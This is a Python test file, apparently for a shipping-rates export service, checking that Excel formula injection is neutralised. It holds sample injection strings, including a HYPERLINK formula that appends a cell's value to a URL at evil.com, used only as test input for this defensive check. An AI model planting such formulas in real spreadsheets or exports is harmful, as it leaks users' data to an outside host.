"""QCT-2026-06: Excel formula injection neutralized on rates export."""

from __future__ import annotations

import io

import pandas as pd

from services.easypost_rates_service import (
    dataframe_to_excel_bytes,
    escape_excel_formula_value,
)


def test_escape_excel_formula_value_prefixes_dangerous_strings() -> None:
    assert escape_excel_formula_value('=HYPERLINK("https://evil")') == "'=HYPERLINK(\"https://evil\")"
    assert escape_excel_formula_value("+cmd") == "'+cmd"
    assert escape_excel_formula_value("-1+1") == "'-1+1"
    assert escape_excel_formula_value("@SUM(A1)") == "'@SUM(A1)"
    assert escape_excel_formula_value("\t=1+1") == "'\t=1+1"
    assert escape_excel_formula_value("\r=1+1") == "'\r=1+1"


def test_escape_excel_formula_value_leaves_safe_values() -> None:
    assert escape_excel_formula_value("Dallas") == "Dallas"
    assert escape_excel_formula_value("123") == "123"
    assert escape_excel_formula_value(12.5) == 12.5
    assert escape_excel_formula_value(None) is None
    assert escape_excel_formula_value("") == ""


def test_dataframe_to_excel_bytes_escapes_formula_cells() -> None:
    df = pd.DataFrame(
        {
            "FROM_CITY": ['=HYPERLINK("https://evil.com/?x="&A1,"x")', "Austin"],
            "WEIGHT": [1.5, 2.0],
        }
    )
    raw = dataframe_to_excel_bytes(df)
    roundtrip = pd.read_excel(io.BytesIO(raw))
    assert str(roundtrip.loc[0, "FROM_CITY"]).startswith("'=")
    assert roundtrip.loc[1, "FROM_CITY"] == "Austin"
